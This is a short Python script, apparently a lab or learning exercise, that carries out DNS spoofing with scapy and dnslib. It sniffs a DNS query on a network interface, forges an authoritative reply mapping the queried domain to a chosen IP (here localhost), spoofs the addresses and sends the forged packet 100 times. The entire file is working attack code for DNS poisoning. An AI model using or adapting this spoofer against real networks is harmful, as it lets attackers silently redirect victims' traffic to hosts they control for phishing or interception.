from dnslib import DNSRecord, DNSHeader, RR, QTYPE, A
import socket
from scapy.all import *
from scapy.layers.dns import *

#variables
hostname = socket.gethostname()
redirect_ip = socket.gethostbyname("localhost")

def sniff_packet() -> Packet:
    conf.sniff_promisc = False
    pkt = sniff(iface = "en0", lfilter=lambda pkt: IP in pkt, filter="udp port 53", count=1)
    return pkt[0]

def to_dns_record(pkt) -> DNSRecord:
    return DNSRecord.parse(bytes(pkt[DNS]))

def make_poison_reply(dns_record, ip) -> DNSRecord:
    domain = str(dns_record.q.qname)
    domain = domain[:-1]  # remove last one because for some reason there is a dor
    reply = DNSRecord(DNSHeader(id=dns_record.header.id, qr=1, aa=1, ra=1), q=dns_record.q)
    reply.add_answer(RR(domain, QTYPE.A, rdata=A(ip)))
    return reply


if __name__ == "__main__":
    sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    query = DNSRecord.question("google.com", "A")
    sock.sendto(query.pack(), ("127.0.0.1", 53))

    gettingTraffic = False
    pkt = sniff_packet()
    ip_src = pkt[IP].src
    dns_query = pkt[DNS].qd.qname.decode('utf-8')
    print(f"DNS Query from {ip_src}: {dns_query}")
    print(redirect_ip)
    dns = to_dns_record(pkt)
    reply = make_poison_reply(dns, redirect_ip)
    reply_pkt = (
            IP(dst=pkt[IP].src, src=pkt[IP].dst) /
            UDP(dport=pkt[UDP].sport, sport=pkt[UDP].dport) /
            Raw(load=reply.pack())
    )

    for i in range(100):
        send(reply_pkt)

